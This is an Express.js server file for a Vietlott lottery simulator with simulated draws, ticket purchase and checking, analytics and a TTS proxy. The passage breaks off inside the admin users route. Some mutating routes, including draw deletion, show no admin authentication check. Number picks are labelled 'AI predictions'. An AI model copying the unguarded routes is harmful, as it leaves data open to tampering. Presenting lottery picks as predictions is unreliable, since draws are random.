import 'dotenv/config';
import express from 'express';
import cors from 'cors';
import compression from 'compression';
import morgan from 'morgan';
import mongoose from 'mongoose';
import DrawResult from './models/DrawResult.js';
import RealVietlottDraw from './models/RealVietlottDraw.js';
import Ticket from './models/Ticket.js';
import JackpotConfig from './models/JackpotConfig.js';
import User from './models/User.js';
import { seedDatabaseIfNeeded, resetSimulationDataOnly } from './seed.js';
import {
  combinationsCount,
  computeGameAnalytics,
  evaluateBoardAgainstDraw,
  generateAIPredictions,
  padNum,
} from './utils/prizeCalculator.js';
import { ensureBaselineRealDraws, syncRealVietlottData } from './utils/realVietlottScraper.js';
import {
  buildCapitalPlanAndBacktest,
  computeMax3DDeepAnalytics,
  evaluateMax3DVariant,
  get3DPermutations,
} from './utils/deepResearchEngine.js';
import {
  helmetSecurityHeaders,
  originIpShieldMiddleware,
  wafFirewallMiddleware,
  deepSanitizeMiddleware,
  hppProtection,
  globalSpeedLimiter,
  globalRateLimiter,
  strictMutationLimiter,
  authRateLimiter,
  buildCorsOptions,
  safeErrorHandler,
  isRequestAdmin,
  requireAdminAuth,
  loginAdminHandler,
  securityConfig,
  securityMetrics,
  securityAuditLogs,
  blockedIpsMap,
  recordSecurityEvent,
  extractClientIp,
} from './middleware/securityMiddleware.js';
import {
  escapeRegex,
  clampLimit,
  maskPhone,
  maskEmail,
  sanitizePlainText,
  assertSafeOutboundUrl,
  BuyTicketSchema,
  CheckTicketSchema,
  CreateDrawSchema,
} from './utils/securityValidation.js';

const app = express();

// Hide Express signature & trust first reverse proxy (Cloudflare / Nginx)
app.disable('x-powered-by');
app.set('trust proxy', 1);

// 1. Security Headers (Helmet CSP, HSTS, NoSniff, Frameguard) & Origin IP Shield
app.use(helmetSecurityHeaders);
app.use(originIpShieldMiddleware);

// 2. Gzip Compression & Restricted CORS Policy
app.use(compression());
app.use(cors(buildCorsOptions()));

// 3. Strict Body Size Limits (Anti-JSON-Bomb & Memory Exhaustion)
app.use(express.json({ limit: '50kb' }));
app.use(express.urlencoded({ extended: false, limit: '50kb' }));

// 4. HTTP Parameter Pollution, WAF Signature Engine, Honeypot & Deep Recursive Sanitizer
app.use(hppProtection);
app.use(wafFirewallMiddleware);
app.use(deepSanitizeMiddleware);

// 5. Minimal Anonymized Access Logging in Dev
if (process.env.NODE_ENV !== 'test') {
  app.use(morgan(':method :url :status :response-time ms'));
}

// 6. Global Anti-DDoS Speed Limiter & Rate Limiter on /api
app.use('/api', globalSpeedLimiter, globalRateLimiter);

const PORT = process.env.PORT || 5000;
const MONGODB_URI = process.env.MONGODB_URI || 'mongodb://127.0.0.1:27017/vietlott_ai';

// Health check (Zero internal IP / server info disclosure)
app.get('/api/health', (req, res) => {
  res.json({
    status: 'ok',
    wafShield: securityConfig.wafEnabled ? 'active' : 'standby',
    originIpProtection: 'masked',
    timestamp: new Date().toISOString(),
  });
});

// Vietnamese TTS Audio Streamer with In-Memory Cache & Anti-SSRF Guard
const ttsAudioCache = new Map();

app.get('/api/tts', async (req, res) => {
  try {
    const rawText = String(req.query.text || '').trim().slice(0, 220);
    const text = sanitizePlainText(rawText, 220);
    if (!text) {
      return res.status(400).json({ message: 'Missing text parameter' });
    }

    if (ttsAudioCache.has(text)) {
      const cachedBuffer = ttsAudioCache.get(text);
      res.set({
        'Content-Type': 'audio/mpeg',
        'Content-Length': cachedBuffer.length,
        'Cache-Control': 'public, max-age=86400',
      });
      return res.send(cachedBuffer);
    }

    const rawTtsUrl = `https://translate.googleapis.com/translate_tts?ie=UTF-8&tl=vi&client=tw-ob&q=${encodeURIComponent(text)}`;
    const safeTtsUrl = assertSafeOutboundUrl(rawTtsUrl);

    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 5000);
    const response = await fetch(safeTtsUrl, {
      headers: {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
      },
      redirect: 'error',
      signal: controller.signal,
    }).finally(() => clearTimeout(timer));

    if (!response.ok) {
      throw new Error(`TTS service unavailable (${response.status})`);
    }

    const arrayBuffer = await response.arrayBuffer();
    const buffer = Buffer.from(arrayBuffer);

    if (ttsAudioCache.size > 300) {
      const firstKey = ttsAudioCache.keys().next().value;
      ttsAudioCache.delete(firstKey);
    }
    ttsAudioCache.set(text, buffer);

    res.set({
      'Content-Type': 'audio/mpeg',
      'Content-Length': buffer.length,
      'Cache-Control': 'public, max-age=86400',
    });
    return res.send(buffer);
  } catch (error) {
    res.status(500).json({ message: 'Không thể tải âm thanh thuyết minh lúc này' });
  }
});

// 1. Dashboard Overview (with automatic PII Masking & Real + Simulation Metrics)
app.get('/api/dashboard', async (req, res, next) => {
  try {
    await ensureBaselineRealDraws();
    const jackpots = await JackpotConfig.find().sort({ jackpot1: -1 }).lean();
    const [
      realPower,
      realMega,
      realMax3d,
      realMax3dPro,
      simPower,
      simMega,
      simMax3d,
      simMax3dPro,
      simKeno,
      totalRealDraws,
    ] = await Promise.all([
      RealVietlottDraw.findOne({ gameType: 'power655' }).sort({ drawId: -1 }).lean(),
      RealVietlottDraw.findOne({ gameType: 'mega645' }).sort({ drawId: -1 }).lean(),
      RealVietlottDraw.findOne({ gameType: 'max3d' }).sort({ drawId: -1 }).lean(),
      RealVietlottDraw.findOne({ gameType: 'max3dpro' }).sort({ drawId: -1 }).lean(),
      DrawResult.findOne({ gameType: 'power655' }).sort({ createdAt: -1, drawId: -1 }).lean(),
      DrawResult.findOne({ gameType: 'mega645' }).sort({ createdAt: -1, drawId: -1 }).lean(),
      DrawResult.findOne({ gameType: 'max3d' }).sort({ createdAt: -1, drawId: -1 }).lean(),
      DrawResult.findOne({ gameType: 'max3dpro' }).sort({ createdAt: -1, drawId: -1 }).lean(),
      DrawResult.findOne({ gameType: 'keno' }).sort({ createdAt: -1, drawId: -1 }).lean(),
      RealVietlottDraw.countDocuments(),
    ]);

    const rawWinningTickets = await Ticket.find({ status: 'won' })
      .sort({ totalWinAmount: -1, createdAt: -1 })
      .limit(6)
      .lean();

    const shouldMask = securityConfig.maskUserPiiByDefault && !isRequestAdmin(req);
    const recentWinningTickets = rawWinningTickets.map((t) => ({
      ...t,
      customerPhone: shouldMask ? maskPhone(t.customerPhone) : t.customerPhone,
    }));

    const [totalDraws, totalTickets, pendingTickets, wonTickets, lostTickets, breakevenTickets] =
      await Promise.all([
        DrawResult.countDocuments(),
        Ticket.countDocuments(),
        Ticket.countDocuments({ status: 'pending' }),
        Ticket.countDocuments({ status: 'won' }),
        Ticket.countDocuments({ status: 'not_won' }),
        Ticket.countDocuments({ outcomeType: { $in: ['win_profit', 'breakeven'] } }),
      ]);

    const ticketsAgg = await Ticket.aggregate([
      {
        $group: {
          _id: null,
          totalTicketSales: { $sum: '$ticketPrice' },
          totalPrizesPaid: { $sum: '$totalWinAmount' },
        },
      },
    ]);

    const salesSummary = ticketsAgg[0] || { totalTicketSales: 0, totalPrizesPaid: 0 };
    const settledTicketsCount = wonTickets + lostTickets;
    const winRatePct =
      settledTicketsCount > 0 ? Number(((wonTickets / settledTicketsCount) * 100).toFixed(1)) : 0;
    const breakevenRatePct =
      settledTicketsCount > 0 ? Number(((breakevenTickets / settledTicketsCount) * 100).toFixed(1)) : 0;
    const loseRatePct =
      settledTicketsCount > 0 ? Number(((lostTickets / settledTicketsCount) * 100).toFixed(1)) : 0;
    const roiPct =
      salesSummary.totalTicketSales > 0
        ? Number(((salesSummary.totalPrizesPaid / salesSummary.totalTicketSales) * 100).toFixed(1))
        : 0;

    res.json({
      jackpots,
      latestDraws: {
        power655: realPower || simPower,
        mega645: realMega || simMega,
        max3d: realMax3d || simMax3d,
        max3dpro: realMax3dPro || simMax3dPro,
        keno: simKeno,
      },
      latestSimulatedDraws: {
        power655: simPower,
        mega645: simMega,
        max3d: simMax3d,
        max3dpro: simMax3dPro,
        keno: simKeno,
      },
      metrics: {
        totalDraws,
        totalRealDraws,
        totalTickets,
        pendingTickets,
        wonTickets,
        lostTickets,
        breakevenTickets,
        settledTicketsCount,
        winRatePct,
        breakevenRatePct,
        loseRatePct,
        roiPct,
        netProfit: salesSummary.totalPrizesPaid - salesSummary.totalTicketSales,
        totalTicketSales: salesSummary.totalTicketSales,
        totalPrizesPaid: salesSummary.totalPrizesPaid,
      },
      recentWinningTickets,
    });
  } catch (error) {
    next(error);
  }
});

// 2. Get Draw Results with filters (Supports Simulated, Real, or Combined)
app.get('/api/draws', async (req, res, next) => {
  try {
    const { gameType, search, limit = 50, dataSource = 'all' } = req.query;
    const filter = {};
    if (gameType && gameType !== 'all') {
      filter.gameType = String(gameType);
    }
    if (search) {
      const safeSearch = escapeRegex(String(search));
      if (safeSearch) {
        filter.drawId = { $regex: safeSearch, $options: 'i' };
      }
    }

    const safeLimit = clampLimit(limit, 50, 5000);

    if (dataSource === 'simulated') {
      const simDraws = await DrawResult.find(filter)
        .sort({ createdAt: -1, drawDate: -1, drawId: -1 })
        .limit(safeLimit)
        .lean();
      return res.json(simDraws.map((d) => ({ ...d, isSimulated: true })));
    }

    if (dataSource === 'real') {
      await ensureBaselineRealDraws();
      const realDraws = await RealVietlottDraw.find(filter)
        .sort({ drawId: -1, drawDate: -1 })
        .limit(safeLimit)
        .lean();
      return res.json(realDraws.map((d) => ({ ...d, isSimulated: false })));
    }

    // Default 'all': Combine Simulated Draws (newest first) + Official Real Draws
    await ensureBaselineRealDraws();
    const [simDraws, realDraws] = await Promise.all([
      DrawResult.find(filter).sort({ createdAt: -1, drawDate: -1, drawId: -1 }).limit(safeLimit).lean(),
      RealVietlottDraw.find(filter).sort({ drawId: -1, drawDate: -1 }).limit(safeLimit).lean(),
    ]);

    const combined = [
      ...simDraws.map((d) => ({ ...d, isSimulated: true })),
      ...realDraws.map((d) => ({ ...d, isSimulated: false })),
    ].slice(0, safeLimit);

    res.json(combined);
  } catch (error) {
    next(error);
  }
});

// 3. Create / Simulate a New Draw Result (3D Studio or Admin) & Settle Pending Simulated Tickets
app.post('/api/draws', strictMutationLimiter, async (req, res, next) => {
  try {
    const parsedBody = CreateDrawSchema.safeParse(req.body || {});
    if (!parsedBody.success) {
      return res.status(400).json({ message: parsedBody.error.issues[0]?.message || 'Dữ liệu kỳ quay không hợp lệ' });
    }
    const {
      gameType = 'power655',
      drawId,
      numbers,
      bonusNumber,
      autoGenerate = false,
      sourceMode = 'studio3d',
    } = parsedBody.data;

    const config = await JackpotConfig.findOne({ gameType });
    const latestSimDraw = await DrawResult.findOne({ gameType }).sort({ createdAt: -1, drawId: -1 });
    const latestRealDraw = await RealVietlottDraw.findOne({ gameType }).sort({ drawId: -1 });

    // Determine new simulated drawId
    let finalDrawId = drawId;
    if (!finalDrawId) {
      if (config?.nextDrawId) {
        finalDrawId = config.nextDrawId;
      } else if (latestSimDraw?.drawId) {
        const numeric = parseInt(latestSimDraw.drawId.replace(/\D/g, ''), 10) + 1;
        finalDrawId = `#${String(numeric).padStart(5, '0')}`;
      } else if (latestRealDraw?.drawId) {
        const numeric = parseInt(latestRealDraw.drawId.replace(/\D/g, ''), 10) + 1;
        finalDrawId = `#${String(numeric).padStart(5, '0')}`;
      } else {
        finalDrawId = '#01425';
      }
    }
    if (!finalDrawId.startsWith('#')) {
      finalDrawId = `#${finalDrawId}`;
    }

    // If this finalDrawId already exists in DrawResult, increment it so every 3D Studio spin records its own session
    const existingSim = await DrawResult.findOne({ gameType, drawId: finalDrawId });
    if (existingSim && !drawId) {
      const numeric = parseInt(finalDrawId.replace(/\D/g, ''), 10) + 1;
      const padLen = gameType === 'keno' ? 6 : 5;
      finalDrawId = `#${String(numeric).padStart(padLen, '0')}`;
    }

    let finalNumbers = numbers;
    let finalBonus = bonusNumber || null;
    let max3dPrizes = { special: [], first: [], second: [], third: [] };
    const gen3 = (n) =>
      Array.from({ length: n }, () => String(Math.floor(Math.random() * 1000)).padStart(3, '0'));

    if (autoGenerate || !finalNumbers || finalNumbers.length === 0) {
      if (gameType === 'power655') {
        const set = new Set();
        while (set.size < 7) {
          set.add(padNum(Math.floor(Math.random() * 55) + 1, 2));
        }
        const arr = Array.from(set);
        finalBonus = arr.pop();
        finalNumbers = arr.sort((a, b) => parseInt(a, 10) - parseInt(b, 10));
      } else if (gameType === 'mega645') {
        const set = new Set();
        while (set.size < 6) {
          set.add(padNum(Math.floor(Math.random() * 45) + 1, 2));
        }
        finalNumbers = Array.from(set).sort((a, b) => parseInt(a, 10) - parseInt(b, 10));
      } else if (gameType === 'max3d' || gameType === 'max3dpro') {
        max3dPrizes = {
          special: gen3(2),
          first: gen3(4),
          second: gen3(6),
          third: gen3(8),
        };
        finalNumbers = [
          ...max3dPrizes.special,
          ...max3dPrizes.first,
          ...max3dPrizes.second,
          ...max3dPrizes.third,
        ];
      } else {
        const set = new Set();
        while (set.size < 20) {
          set.add(padNum(Math.floor(Math.random() * 80) + 1, 2));
        }
        finalNumbers = Array.from(set).sort((a, b) => parseInt(a, 10) - parseInt(b, 10));
      }
    } else {
      if (gameType === 'max3d' || gameType === 'max3dpro') {
        // Support 6 single-digit balls from 3D Studio (forming 2 Special 3-digit sets) OR direct 3-digit strings
        const allSingleDigits = finalNumbers.every((n) => String(n).trim().length === 1);
        let threeDigitList = [];
        if (allSingleDigits && finalNumbers.length >= 6) {
          const sp1 = `${finalNumbers[0]}${finalNumbers[1]}${finalNumbers[2]}`;
          const sp2 = `${finalNumbers[3]}${finalNumbers[4]}${finalNumbers[5]}`;
          threeDigitList = [sp1, sp2];
        } else {
          threeDigitList = finalNumbers.map((n) => String(n).replace(/\D/g, '').padStart(3, '0').slice(0, 3));
        }
        while (threeDigitList.length < 20) {
          threeDigitList.push(gen3(1)[0]);
        }
        max3dPrizes.special = threeDigitList.slice(0, 2);
        max3dPrizes.first = threeDigitList.slice(2, 6);
        max3dPrizes.second = threeDigitList.slice(6, 12);
        max3dPrizes.third = threeDigitList.slice(12, 20);
        finalNumbers = threeDigitList.slice(0, 20);
      } else {
        finalNumbers = finalNumbers.map((n) => padNum(n, 2));
        finalNumbers.sort((a, b) => parseInt(a, 10) - parseInt(b, 10));
      }
      if (finalBonus) finalBonus = padNum(finalBonus, 2);
    }

    const jp1Amount = config?.jackpot1 || 45000000000;
    const jp2Amount = config?.jackpot2 || 4200000000;

    const prizeBreakdown =
      gameType === 'power655'
        ? [
            { tier: 'jackpot1', name: 'Giải Jackpot 1', matchCondition: '6 số', prizeValue: jp1Amount, winnersCount: 0 },
            { tier: 'jackpot2', name: 'Giải Jackpot 2', matchCondition: '5 số + 1 số ĐB', prizeValue: jp2Amount, winnersCount: 1 },
            { tier: 'first', name: 'Giải Nhất', matchCondition: '5 số', prizeValue: 40000000, winnersCount: 24 },
            { tier: 'second', name: 'Giải Nhì', matchCondition: '4 số', prizeValue: 500000, winnersCount: 1480 },
            { tier: 'third', name: 'Giải Ba', matchCondition: '3 số', prizeValue: 50000, winnersCount: 29400 },
          ]
        : gameType === 'mega645'
        ? [
            { tier: 'jackpot1', name: 'Giải Jackpot', matchCondition: '6 số', prizeValue: jp1Amount, winnersCount: 0 },
            { tier: 'first', name: 'Giải Nhất', matchCondition: '5 số', prizeValue: 10000000, winnersCount: 52 },
            { tier: 'second', name: 'Giải Nhì', matchCondition: '4 số', prizeValue: 300000, winnersCount: 2610 },
            { tier: 'third', name: 'Giải Ba', matchCondition: '3 số', prizeValue: 30000, winnersCount: 42150 },
          ]
        : [];

    // Evaluate all pending simulated tickets for this gameType (matching finalDrawId or currently pending for this gameType)
    const pendingTickets = await Ticket.find({
      gameType,
      $or: [{ status: 'pending' }, { drawId: finalDrawId }],
    });

    let settledTicketsCount = 0;
    let settledWinnersCount = 0;
    let breakevenTicketsCount = 0;
    let loseTicketsCount = 0;
    let totalTicketCost = 0;
    let totalPrizeWon = 0;
    const ticketSummaries = [];

    const drawTempObj = {
      gameType,
      drawId: finalDrawId,
      numbers: finalNumbers,
      bonusNumber: finalBonus,
      max3dPrizes,
      jackpot1Amount: jp1Amount,
      jackpot2Amount: jp2Amount,
    };

    for (const ticket of pendingTickets) {
      let totalWin = 0;
      let bestPrize = null;

      ticket.boards = ticket.boards.map((board) => {
        const evalRes = evaluateBoardAgainstDraw(gameType, board.numbers, drawTempObj);
        totalWin += evalRes.winAmount;
        if (evalRes.prizeName && (!bestPrize || evalRes.winAmount > 0)) {
          bestPrize = evalRes.prizeName;
        }
        return {
          boardLabel: board.boardLabel,
          numbers: board.numbers,
          matchedNumbers: evalRes.matchedNumbers,
          matchedBonus: evalRes.matchedBonus,
          prizeName: evalRes.prizeName,
          winAmount: evalRes.winAmount,
        };
      });

      const cost = ticket.ticketPrice || 10000;
      const net = totalWin - cost;
      const roi = cost > 0 ? Number(((totalWin / cost) * 100).toFixed(1)) : 0;
      let outcomeType = 'lose';
      if (totalWin > cost) outcomeType = 'win_profit';
      else if (totalWin === cost && totalWin > 0) outcomeType = 'breakeven';
      else if (totalWin > 0 && totalWin < cost) outcomeType = 'partial_recovery';

      ticket.drawId = finalDrawId;
      ticket.totalWinAmount = totalWin;
      ticket.netProfit = net;
      ticket.roiPct = roi;
      ticket.outcomeType = outcomeType;
      ticket.bestPrizeName = bestPrize;
      ticket.status = totalWin > 0 ? 'won' : 'not_won';
      ticket.settledDrawNumbers = finalNumbers;
      ticket.settledBonusNumber = finalBonus;
      await ticket.save();

      settledTicketsCount++;
      totalTicketCost += cost;
      totalPrizeWon += totalWin;
      if (totalWin > 0) settledWinnersCount++;
      else loseTicketsCount++;
      if (totalWin >= cost) breakevenTicketsCount++;

      ticketSummaries.push({
        ticketCode: ticket.ticketCode,
        playType: ticket.playType,
        sourceTab: ticket.sourceTab || 'tu_chon',
        strategyName: ticket.strategyName || 'Vé mua mô phỏng',
        boards: ticket.boards,
        ticketPrice: cost,
        totalWinAmount: totalWin,
        netProfit: net,
        roiPct: roi,
        outcomeType,
        bestPrizeName: bestPrize,
      });
    }

    const winRatePct =
      settledTicketsCount > 0 ? Number(((settledWinnersCount / settledTicketsCount) * 100).toFixed(1)) : 0;
    const breakevenRatePct =
      settledTicketsCount > 0 ? Number(((breakevenTicketsCount / settledTicketsCount) * 100).toFixed(1)) : 0;
    const loseRatePct =
      settledTicketsCount > 0 ? Number(((loseTicketsCount / settledTicketsCount) * 100).toFixed(1)) : 0;
    const roiPct =
      totalTicketCost > 0 ? Number(((totalPrizeWon / totalTicketCost) * 100).toFixed(1)) : 0;

    const newDraw = await DrawResult.findOneAndUpdate(
      { gameType, drawId: finalDrawId },
      {
        gameType,
        drawId: finalDrawId,
        drawDate: new Date(),
        numbers: finalNumbers,
        bonusNumber: finalBonus,
        max3dPrizes,
        jackpot1Amount: jp1Amount,
        jackpot2Amount: jp2Amount,
        jackpot1Winners: 0,
        jackpot2Winners: gameType === 'power655' ? 1 : 0,
        prizeBreakdown,
        totalRevenue: 38500000000,
        isSimulated: true,
        sourceMode,
        settledTicketsCount,
        settledWinnersCount,
        breakevenTicketsCount,
        loseTicketsCount,
        totalTicketCost,
        totalPrizeWon,
        netProfit: totalPrizeWon - totalTicketCost,
        winRatePct,
        breakevenRatePct,
        loseRatePct,
        roiPct,
        ticketSummaries,
      },
      { upsert: true, new: true }
    );

    // Advance JackpotConfig to the next drawId
    if (config) {
      const numeric = parseInt(finalDrawId.replace(/\D/g, ''), 10);
      const padLen = gameType === 'keno' ? 6 : 5;
      config.currentDrawId = finalDrawId;
      config.nextDrawId = `#${String(numeric + 1).padStart(padLen, '0')}`;
      if (gameType === 'power655') {
        config.jackpot1 += 3250000000;
        config.jackpot2 += 380000000;
      } else if (gameType === 'mega645') {
        config.jackpot1 += 2150000000;
      }
      await config.save();
    }

    res.status(201).json({
      draw: newDraw,
      settledTicketsCount,
      settledWinnersCount,
      breakevenTicketsCount,
      loseTicketsCount,
      totalTicketCost,
      totalPrizeWon,
      netProfit: totalPrizeWon - totalTicketCost,
      winRatePct,
      breakevenRatePct,
      loseRatePct,
      roiPct,
      ticketSummaries,
      updatedConfig: config,
    });
  } catch (error) {
    next(error);
  }
});

// Delete draw result (Admin)
app.delete('/api/draws/:id', strictMutationLimiter, async (req, res, next) => {
  try {
    await DrawResult.findByIdAndDelete(req.params.id);
    res.json({ success: true });
  } catch (error) {
    next(error);
  }
});

// 4. Automatic Ticket Checker (Dò vé số tự động qua 1 kỳ hoặc nhiều kỳ, hỗ trợ Thật & Mô Phỏng)
app.post('/api/check-ticket', async (req, res, next) => {
  try {
    const parsed = CheckTicketSchema.safeParse(req.body || {});
    if (!parsed.success) {
      return res.status(400).json({ message: parsed.error.issues[0]?.message || 'Vui lòng chọn bộ số cần dò!' });
    }
    const { gameType, numbers, drawId, checkRange, dataSource = 'all' } = parsed.data;

    let draws = [];
    if (drawId && drawId !== 'all') {
      let single = await DrawResult.findOne({ gameType, drawId: String(drawId).trim() }).lean();
      if (!single) {
        single = await RealVietlottDraw.findOne({ gameType, drawId: String(drawId).trim() }).lean();
      }
      if (single) draws = [single];
    } else {
      const safeRange = clampLimit(checkRange, 30, 5000);
      if (dataSource === 'simulated') {
        draws = await DrawResult.find({ gameType })
          .sort({ createdAt: -1, drawDate: -1, drawId: -1 })
          .limit(safeRange)
          .lean();
      } else if (dataSource === 'real') {
        await ensureBaselineRealDraws();
        draws = await RealVietlottDraw.find({ gameType })
          .sort({ drawId: -1, drawDate: -1 })
          .limit(safeRange)
          .lean();
      } else {
        await ensureBaselineRealDraws();
        const [simList, realList] = await Promise.all([
          DrawResult.find({ gameType }).sort({ createdAt: -1, drawId: -1 }).limit(safeRange).lean(),
          RealVietlottDraw.find({ gameType }).sort({ drawId: -1, drawDate: -1 }).limit(safeRange).lean(),
        ]);
        draws = [
          ...simList.map((d) => ({ ...d, isSimulated: true })),
          ...realList.map((d) => ({ ...d, isSimulated: false })),
        ].slice(0, safeRange);
      }
    }

    const results = draws.map((draw) => {
      const evaluation = evaluateBoardAgainstDraw(gameType, numbers, draw);
      return {
        drawId: draw.drawId,
        drawDate: draw.drawDate,
        drawDateStr: draw.drawDateStr,
        isSimulated: Boolean(draw.isSimulated),
        drawNumbers: draw.numbers,
        bonusNumber: draw.bonusNumber,
        matchedNumbers: evaluation.matchedNumbers,
        matchedBonus: evaluation.matchedBonus,
        matchCount: evaluation.matchedNumbers.length,
        prizeName: evaluation.prizeName,
        winAmount: evaluation.winAmount,
        isWinner: evaluation.winAmount > 0,
      };
    });

    const winningDraws = results.filter((r) => r.isWinner);
    const totalWinAmount = winningDraws.reduce((acc, r) => acc + r.winAmount, 0);

    res.json({
      gameType,
      selectedNumbers: numbers,
      totalDrawsChecked: results.length,
      winningCount: winningDraws.length,
      totalWinAmount,
      results,
    });
  } catch (error) {
    next(error);
  }
});

// Helper to load draws by dataSource ('real' | 'simulated' | 'all')
async function getDrawsBySource(gameType, dataSource = 'real', safeLimit = 50) {
  await ensureBaselineRealDraws();
  const gt = String(gameType);
  if (dataSource === 'simulated') {
    const simDraws = await DrawResult.find({ gameType: gt })
      .sort({ createdAt: -1, drawDate: -1, drawId: -1 })
      .limit(safeLimit)
      .lean();
    if (simDraws.length > 0) {
      return { draws: simDraws, activeSource: 'simulated' };
    }
    // If no simulated draws yet, fallback to real draws so charts aren't empty
    const fallback = await RealVietlottDraw.find({ gameType: gt })
      .sort({ drawId: -1, drawDate: -1 })
      .limit(safeLimit)
      .lean();
    return { draws: fallback, activeSource: 'real_fallback' };
  }

  if (dataSource === 'all') {
    const [simList, realList] = await Promise.all([
      DrawResult.find({ gameType: gt }).sort({ createdAt: -1, drawId: -1 }).limit(safeLimit).lean(),
      RealVietlottDraw.find({ gameType: gt }).sort({ drawId: -1, drawDate: -1 }).limit(safeLimit).lean(),
    ]);
    return { draws: [...simList, ...realList].slice(0, safeLimit), activeSource: 'all' };
  }

  const realDraws = await RealVietlottDraw.find({ gameType: gt })
    .sort({ drawId: -1, drawDate: -1 })
    .limit(safeLimit)
    .lean();
  return { draws: realDraws, activeSource: 'real' };
}

// 5. Analytics & Frequency / Overdue (Lô gan) Statistics (Supports Real, Simulated 3D Studio, or Combined)
app.get('/api/analytics/:gameType', async (req, res, next) => {
  try {
    const { gameType } = req.params;
    const { limit = 50, dataSource = 'real' } = req.query;
    const safeLimit = clampLimit(limit, 50, 5000);

    const { draws, activeSource } = await getDrawsBySource(gameType, String(dataSource), safeLimit);
    const analytics = computeGameAnalytics(gameType, draws);
    const aiRecommendations = generateAIPredictions(gameType, analytics, 'balanced');

    res.json({
      ...analytics,
      dataSource: activeSource,
      aiRecommendations,
    });
  } catch (error) {
    next(error);
  }
});

// 6. AI Smart Number Generator with Custom Strategy
app.post('/api/analytics/ai-predict', async (req, res, next) => {
  try {
    const {
      gameType = 'power655',
      strategy = 'balanced',
      luckySeed = '',
      dataSource = 'real',
      limit = 50,
    } = req.body || {};
    const safeSeed = sanitizePlainText(String(luckySeed || ''), 60);
    const safeLimit = clampLimit(limit, 50, 5000);
    const { draws, activeSource } = await getDrawsBySource(gameType, String(dataSource), safeLimit);
    const analytics = computeGameAnalytics(gameType, draws);
    const predictions = generateAIPredictions(gameType, analytics, String(strategy), safeSeed);

    res.json({
      gameType,
      strategy,
      dataSource: activeSource,
      predictions,
    });
  } catch (error) {
    next(error);
  }
});

// 7. Tickets List (with PII Masking) & Purchase Simulated Ticket (with Zod Validation)
app.get('/api/tickets', async (req, res, next) => {
  try {
    const { gameType, status } = req.query;
    const filter = {};
    if (gameType && gameType !== 'all') filter.gameType = String(gameType);
    if (status && status !== 'all') filter.status = String(status);

    const rawTickets = await Ticket.find(filter).sort({ createdAt: -1 }).limit(200).lean();
    const shouldMask = securityConfig.maskUserPiiByDefault && !isRequestAdmin(req);
    const tickets = rawTickets.map((t) => ({
      ...t,
      customerPhone: shouldMask ? maskPhone(t.customerPhone) : t.customerPhone,
    }));

    res.json(tickets);
  } catch (error) {
    next(error);
  }
});

app.post('/api/tickets', strictMutationLimiter, async (req, res, next) => {
  try {
    const parsed = BuyTicketSchema.safeParse(req.body || {});
    if (!parsed.success) {
      return res.status(400).json({ message: parsed.error.issues[0]?.message || 'Dữ liệu đặt vé không hợp lệ!' });
    }
    const {
      customerName,
      customerPhone,
      gameType,
      drawId,
      playType,
      sourceTab,
      strategyName,
      expectedWinRatePct,
      expectedBreakevenRatePct,
      boards,
    } = parsed.data;

    const config = await JackpotConfig.findOne({ gameType });
    const targetDrawId = drawId || config?.nextDrawId || '#01425';

    // Calculate ticket price based on combinations (Bao 7 = 70k, Bao 8 = 280k, Standard/3D = 10k per board)
    let totalPrice = 0;
    boards.forEach((b) => {
      const len = (b.numbers || []).length;
      if ((gameType === 'power655' || gameType === 'mega645') && len > 6) {
        totalPrice += combinationsCount(len, 6) * 10000;
      } else {
        totalPrice += 10000;
      }
    });

    // Only auto-settle immediately if targetDrawId already exists in RealVietlottDraw (past draw check)
    // Otherwise keep status = 'pending' so the user can spin it in the 3D Studio!
    let existingDraw = null;
    if (drawId && drawId === config?.currentDrawId) {
      existingDraw =
        (await DrawResult.findOne({ gameType, drawId: targetDrawId })) ||
        (await RealVietlottDraw.findOne({ gameType, drawId: targetDrawId }));
    }

    let status = 'pending';
    let outcomeType = 'pending';
    let totalWinAmount = 0;
    let bestPrizeName = null;

    const evaluatedBoards = boards.map((b, idx) => {
      const label = b.boardLabel || String.fromCharCode(65 + idx);
      if (existingDraw) {
        const evalRes = evaluateBoardAgainstDraw(gameType, b.numbers, existingDraw);
        totalWinAmount += evalRes.winAmount;
        if (evalRes.prizeName && !bestPrizeName) bestPrizeName = evalRes.prizeName;
        return {
          boardLabel: label,
          numbers: b.numbers,
          matchedNumbers: evalRes.matchedNumbers,
          matchedBonus: evalRes.matchedBonus,
          prizeName: evalRes.prizeName,
          winAmount: evalRes.winAmount,
        };
      }
      return {
        boardLabel: label,
        numbers: b.numbers,
        matchedNumbers: [],
        matchedBonus: false,
        prizeName: null,
        winAmount: 0,
      };
    });

    const netProfit = existingDraw ? totalWinAmount - totalPrice : 0;
    const roiPct = existingDraw && totalPrice > 0 ? Number(((totalWinAmount / totalPrice) * 100).toFixed(1)) : 0;

    if (existingDraw) {
      status = totalWinAmount > 0 ? 'won' : 'not_won';
      if (totalWinAmount > totalPrice) outcomeType = 'win_profit';
      else if (totalWinAmount === totalPrice && totalWinAmount > 0) outcomeType = 'breakeven';
      else if (totalWinAmount > 0) outcomeType = 'partial_recovery';
      else outcomeType = 'lose';
    }

    const prefix =
      gameType === 'power655'
        ? 'PWR'
        : gameType === 'mega645'
        ? 'MGA'
        : gameType === 'max3dpro'
        ? '3DP'
        : gameType === 'max3d'
        ? 'M3D'
        : 'KNO';
    const randomCode = Math.floor(100000 + Math.random() * 900000);
    const ticketCode = `VL-${prefix}-${randomCode}`;

    const newTicket = await Ticket.create({
      ticketCode,
      customerName,
      customerPhone,
      gameType,
      drawId: targetDrawId,
      playType,
      sourceTab: sanitizePlainText(sourceTab || 'tu_chon', 50),
      strategyName: sanitizePlainText(strategyName || 'Tự chọn bộ số mô phỏng', 160),
      expectedWinRatePct: Number(expectedWinRatePct) || 0,
      expectedBreakevenRatePct: Number(expectedBreakevenRatePct) || 0,
      boards: evaluatedBoards,
      ticketPrice: totalPrice,
      status,
      outcomeType,
      totalWinAmount,
      netProfit,
      roiPct,
      bestPrizeName,
      settledDrawNumbers: existingDraw ? existingDraw.numbers || [] : [],
      settledBonusNumber: existingDraw ? existingDraw.bonusNumber || null : null,
    });

    res.status(201).json(newTicket);
  } catch (error) {
    next(error);
  }
});

// 8. Admin Management & Clean Simulation Reset Endpoints
app.get('/api/admin/users', async (req, res, next) => {
  try {
    const rawUsers = await User.find().sort({ totalWon: -1, createdAt: -1 }).lean();
    const shouldMask = securityConfig.maskUserPiiByDefault && !isRequestAdmin(req);
    const users = rawUsers.map((u) => ({
